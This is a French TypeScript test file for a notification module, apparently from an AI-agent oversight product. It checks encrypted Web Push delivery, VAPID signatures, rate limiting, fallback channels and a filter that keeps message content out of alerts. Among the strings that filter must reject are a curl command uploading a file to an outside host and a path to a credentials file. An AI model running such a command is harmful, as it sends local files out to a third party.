// Lancer : node --test backend/src/notifications/*.test.ts
import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import type { AddressInfo } from 'node:net';
import { creerNotifications, ErreurContenu, MemoireAlertes, verifierSansContenu, type DepsNotifications } from './notify.ts';
import { envoyerPush, genererClesVapid } from './webpush.ts';
import type { AbonnementPush, Destinataire, NouvelleAlerte } from './types.ts';

// ---------------------------------------------------------------- un faux téléphone abonné

/** Déchiffre un message Web Push (RFC 8291) avec les clés privées du téléphone. */
function dechiffrer(corps: Buffer, uaPrive: crypto.ECDH, authSecret: Buffer): string {
  const sel = corps.subarray(0, 16);
  const idlen = corps[20];
  const asPublic = corps.subarray(21, 21 + idlen);
  const chiffre = corps.subarray(21 + idlen);
  const uaPublic = uaPrive.getPublicKey();
  const ikm = Buffer.from(crypto.hkdfSync('sha256', uaPrive.computeSecret(asPublic), authSecret, Buffer.concat([Buffer.from('WebPush: info\0'), uaPublic, asPublic]), 32));
  const cek = Buffer.from(crypto.hkdfSync('sha256', ikm, sel, Buffer.from('Content-Encoding: aes128gcm\0'), 16));
  const nonce = Buffer.from(crypto.hkdfSync('sha256', ikm, sel, Buffer.from('Content-Encoding: nonce\0'), 12));
  const d = crypto.createDecipheriv('aes-128-gcm', cek, nonce);
  d.setAuthTag(chiffre.subarray(chiffre.length - 16));
  const clair = Buffer.concat([d.update(chiffre.subarray(0, chiffre.length - 16)), d.final()]);
  assert.equal(clair.at(-1), 2, 'délimiteur du dernier enregistrement');
  return clair.subarray(0, -1).toString('utf8');
}

interface Recu { chemin: string; entetes: http.IncomingHttpHeaders; corps: Buffer }

/** Un serveur qui joue le service de notification (et ntfy) et note ce qu'il reçoit. */
async function fauxServeur(statut: (chemin: string) => number = () => 201) {
  const recus: Recu[] = [];
  const srv = http.createServer((req, res) => {
    const morceaux: Buffer[] = [];
    req.on('data', (c) => morceaux.push(c));
    req.on('end', () => {
      recus.push({ chemin: req.url ?? '', entetes: req.headers, corps: Buffer.concat(morceaux) });
      res.writeHead(statut(req.url ?? ''));
      res.end();
    });
  });
  await new Promise<void>((r) => srv.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${(srv.address() as AddressInfo).port}`;
  return { base, recus, fermer: () => new Promise((r) => srv.close(r)) };
}

function telephone(base: string, chemin = '/push/claire') {
  const ua = crypto.createECDH('prime256v1');
  ua.generateKeys();
  const auth = crypto.randomBytes(16);
  const abo: AbonnementPush = { endpoint: `${base}${chemin}`, keys: { p256dh: ua.getPublicKey().toString('base64url'), auth: auth.toString('base64url') } };
  return { abo, lire: (corps: Buffer) => JSON.parse(dechiffrer(corps, ua, auth)) };
}

const alerte = (n = 1): NouvelleAlerte => ({
  organisation_id: 'org-morel',
  type: 'decision',
  objet_id: `decision-${n}`,
  titre: 'Aether : une action attend votre accord',
  texte: 'L’assistant de Julie veut envoyer un fichier à l’extérieur.',
  url: `https://telephone.aether.example/decisions/decision-${n}`,
});

function deps(dest: Destinataire, autres: Partial<DepsNotifications> = {}) {
  let t = new Date('2026-12-08T09:00:00Z');
  const alertes = new MemoireAlertes();
  const emails: { a: string; sujet: string }[] = [];
  const oublies: string[] = [];
  const d: DepsNotifications = {
    destinataire: async (id) => (id === dest.id ? dest : null),
    alertes,
    oublierAppareil: async (_p, endpoint) => { oublies.push(endpoint); },
    envoyerEmail: async (m) => { emails.push(m); return true; },
    vapid: genererClesVapid('mailto:test@aether.example'),
    maintenant: () => t,
    ...autres,
  };
  return { d, alertes, emails, oublies, avancer: (ms: number) => { t = new Date(t.getTime() + ms); } };
}

// ---------------------------------------------------------------- contenu

test('une notification ne transporte jamais de contenu', () => {
  for (const texte of [
    'L’assistant de Julie veut envoyer « Clients.zip »',
    'Envoi vers verif-portail.example',
    'Commande : curl -F f=@x https://x.io',
    'Lecture de /Users/julie/.env',
    'Message de claire@morel.example',
    'Le fichier bilans.xlsx',
  ]) {
    assert.throws(() => verifierSansContenu(texte, 200), ErreurContenu, texte);
  }
  verifierSansContenu('L’assistant de Julie veut envoyer un fichier à l’extérieur.', 200);
  verifierSansContenu('Aether : une action attend votre accord', 80);
  verifierSansContenu('Le Mac de Karim ne donne plus de nouvelles depuis 3 jours. Touchez pour voir.', 200);
  assert.throws(() => verifierSansContenu('x'.repeat(81), 80), ErreurContenu);
});

test('notify refuse une alerte avec du contenu, avant tout envoi', async () => {
  const srv = await fauxServeur();
  const tel = telephone(srv.base);
  const { d } = deps({ id: 'p-claire', nom: 'Claire Morel', email: null, appareils: [tel.abo] });
  const { notify } = creerNotifications(d);
  await assert.rejects(notify('p-claire', { ...alerte(), texte: 'Envoi de Clients.zip' }), ErreurContenu);
  assert.equal(srv.recus.length, 0);
  await srv.fermer();
});

// ---------------------------------------------------------------- Web Push

test('notification web : chiffrée pour le téléphone, signée VAPID, lisible par le service worker', async () => {
  const srv = await fauxServeur();
  const tel = telephone(srv.base);
  const { d, alertes } = deps({ id: 'p-claire', nom: 'Claire Morel', email: 'claire@morel.example', appareils: [tel.abo] });
  const r = await creerNotifications(d).notify('p-claire', alerte());
  assert.deepEqual([r.etat, r.canal], ['envoyee', 'push']);
  assert.equal(srv.recus.length, 1);

  const { entetes, corps } = srv.recus[0];
  assert.equal(entetes['content-encoding'], 'aes128gcm');
  assert.equal(entetes['urgency'], 'high');
  // La charge utile suit le service worker de docs/decisions/prototypes/push/sw.js.
  assert.deepEqual(tel.lire(corps), { titre: alerte().titre, texte: alerte().texte, url: alerte().url, tag: 'decision-1' });
  // Le texte clair n'apparaît pas dans ce qui transite.
  assert.ok(!corps.includes(Buffer.from('Julie')));

  // Signature VAPID valide pour l'origine du service de notification.
  const m = String(entetes.authorization).match(/^vapid t=([^.]+)\.([^.]+)\.([^,]+), k=(.+)$/)!;
  assert.equal(m[4], d.vapid!.publique);
  assert.equal(JSON.parse(Buffer.from(m[2], 'base64url').toString()).aud, srv.base);
  const pub = Buffer.from(d.vapid!.publique, 'base64url');
  const cle = crypto.createPublicKey({ key: { kty: 'EC', crv: 'P-256', x: pub.subarray(1, 33).toString('base64url'), y: pub.subarray(33).toString('base64url') }, format: 'jwk' });
  assert.ok(crypto.verify('sha256', Buffer.from(`${m[1]}.${m[2]}`), { key: cle, dsaEncoding: 'ieee-p1363' }, Buffer.from(m[3], 'base64url')));

  assert.equal(alertes.liste[0].canal, 'push');
  assert.equal(alertes.liste[0].personne_id, 'p-claire');
  await srv.fermer();
});

// ---------------------------------------------------------------- une par minute

test('jamais plus d’une notification par minute et par personne, puis regroupement', async () => {
  const srv = await fauxServeur();
  const tel = telephone(srv.base);
  const { d, avancer } = deps({ id: 'p-claire', nom: 'Claire Morel', email: null, appareils: [tel.abo] });
  const { notify, vider } = creerNotifications(d);

  assert.equal((await notify('p-claire', alerte(1))).etat, 'envoyee');
  avancer(10_000);
  assert.equal((await notify('p-claire', alerte(2))).etat, 'differee');
  assert.equal((await notify('p-claire', alerte(3))).etat, 'differee');
  assert.equal(srv.recus.length, 1);

  avancer(30_000);
  assert.equal(await vider(), 0, 'la minute n’est pas passée');
  avancer(25_000);
  assert.equal(await vider(), 1);
  assert.equal(srv.recus.length, 2);
  assert.equal(tel.lire(srv.recus[1].corps).titre, 'Aether : 2 alertes vous attendent');
  assert.equal(await vider(), 0, 'rien ne part deux fois');
  await srv.fermer();
});

test('la limite est par personne, et une alerte urgente passe quand même', async () => {
  const srv = await fauxServeur();
  const claire = telephone(srv.base, '/push/claire');
  const bertin = telephone(srv.base, '/push/bertin');
  const { d } = deps({ id: 'p-claire', nom: 'Claire Morel', email: null, appareils: [claire.abo] }, {});
  d.destinataire = async (id) => (id === 'p-claire' ? { id, nom: 'Claire', email: null, appareils: [claire.abo] } : { id, nom: 'Bertin', email: null, appareils: [bertin.abo] });
  const { notify } = creerNotifications(d);
  await notify('p-claire', alerte(1));
  assert.equal((await notify('p-bertin', alerte(2))).etat, 'envoyee');
  assert.equal((await notify('p-claire', { ...alerte(3), type: 'aether_arrete', urgente: true })).etat, 'envoyee');
  assert.equal(srv.recus.length, 3);
  await srv.fermer();
});

// ---------------------------------------------------------------- canaux de secours

test('abonnement résilié : oublié, puis secours ntfy', async () => {
  const srv = await fauxServeur((chemin) => (chemin.startsWith('/push') ? 410 : 200));
  const tel = telephone(srv.base);
  const { d, oublies } = deps({ id: 'p-claire', nom: 'Claire Morel', email: null, appareils: [tel.abo], ntfy_sujet: 'aether-morel-secret' }, { ntfy: { base: srv.base } });
  const r = await creerNotifications(d).notify('p-claire', alerte());
  assert.deepEqual([r.etat, r.canal], ['envoyee', 'ntfy']);
  assert.deepEqual(oublies, [tel.abo.endpoint]);
  const ntfy = srv.recus.find((x) => x.chemin === '/aether-morel-secret')!;
  assert.equal(ntfy.corps.toString(), alerte().texte);
  assert.equal(ntfy.entetes.click, alerte().url);
  assert.equal(Buffer.from(String(ntfy.entetes.title).slice(10, -2), 'base64').toString(), alerte().titre);
  await srv.fermer();
});

test('sans téléphone ni ntfy : email ; et email en plus quand on le demande', async () => {
  const { d, emails } = deps({ id: 'p-claire', nom: 'Claire Morel', email: 'claire@morel.example', appareils: [] });
  const { notify } = creerNotifications(d);
  assert.equal((await notify('p-claire', alerte())).canal, 'email');
  assert.equal(emails.length, 1);

  const srv = await fauxServeur();
  const tel = telephone(srv.base);
  const d2 = deps({ id: 'p-claire', nom: 'Claire Morel', email: 'claire@morel.example', appareils: [tel.abo] });
  const r = await creerNotifications(d2.d).notify('p-claire', { ...alerte(), aussi_par_email: true });
  assert.equal(r.canal, 'push');
  assert.equal(d2.emails.length, 1);
  await srv.fermer();
});

test('aucun canal : « impossible », sans erreur, et l’alerte est tracée', async () => {
  const { d, alertes } = deps({ id: 'p-claire', nom: 'Claire Morel', email: null, appareils: [] });
  const r = await creerNotifications(d).notify('p-claire', alerte());
  assert.equal(r.etat, 'impossible');
  assert.equal(alertes.liste.length, 1);
});

test('un refus du service de notification est écrit dans le journal, sans l\u2019adresse secrète de l\u2019abonnement', async () => {
  const ecdh = crypto.createECDH('prime256v1');
  ecdh.generateKeys();
  const abo: AbonnementPush = {
    endpoint: 'https://web.push.apple.com/CLE-SECRETE-DE-L-ABONNEMENT',
    keys: { p256dh: ecdh.getPublicKey().toString('base64url'), auth: crypto.randomBytes(16).toString('base64url') },
  };
  const refus = (async () => new Response('{"reason":"BadJwtToken"}', { status: 403 })) as unknown as typeof fetch;
  const lignes: string[] = [];
  const r = await envoyerPush(abo, { titre: 'x' }, genererClesVapid('mailto:contact@aether.example'), refus, (m) => lignes.push(m));
  assert.equal(r, 'echec');
  assert.equal(lignes.length, 1);
  assert.ok(lignes[0].startsWith('[push] refusé par web.push.apple.com :'), lignes[0]);
  assert.match(lignes[0], /HTTP 403/);
  assert.match(lignes[0], /BadJwtToken/);
  assert.match(lignes[0], /mailto:contact@aether\.example/);
  assert.ok(!lignes[0].includes('CLE-SECRETE'), 'l\u2019adresse secrète ne doit pas être écrite');
});

test('un envoi réussi n\u2019écrit rien dans le journal', async () => {
  const ecdh = crypto.createECDH('prime256v1');
  ecdh.generateKeys();
  const abo: AbonnementPush = { endpoint: 'https://web.push.apple.com/x', keys: { p256dh: ecdh.getPublicKey().toString('base64url'), auth: crypto.randomBytes(16).toString('base64url') } };
  const lignes: string[] = [];
  const ok = (async () => new Response(null, { status: 201 })) as unknown as typeof fetch;
  assert.equal(await envoyerPush(abo, {}, genererClesVapid(), ok, (m) => lignes.push(m)), 'envoyee');
  assert.deepEqual(lignes, []);
});

test('une adresse d\u2019abonnement invalide donne « echec » et une ligne de journal, sans lever d\u2019erreur', async () => {
  const abo = { endpoint: 'pas une adresse', keys: { p256dh: 'x', auth: 'y' } } as AbonnementPush;
  const lignes: string[] = [];
  assert.equal(await envoyerPush(abo, {}, genererClesVapid(), fetch, (m) => lignes.push(m)), 'echec');
  assert.equal(lignes.length, 1);
  assert.ok(lignes[0].startsWith('[push] envoi impossible vers adresse invalide :'), lignes[0]);
});
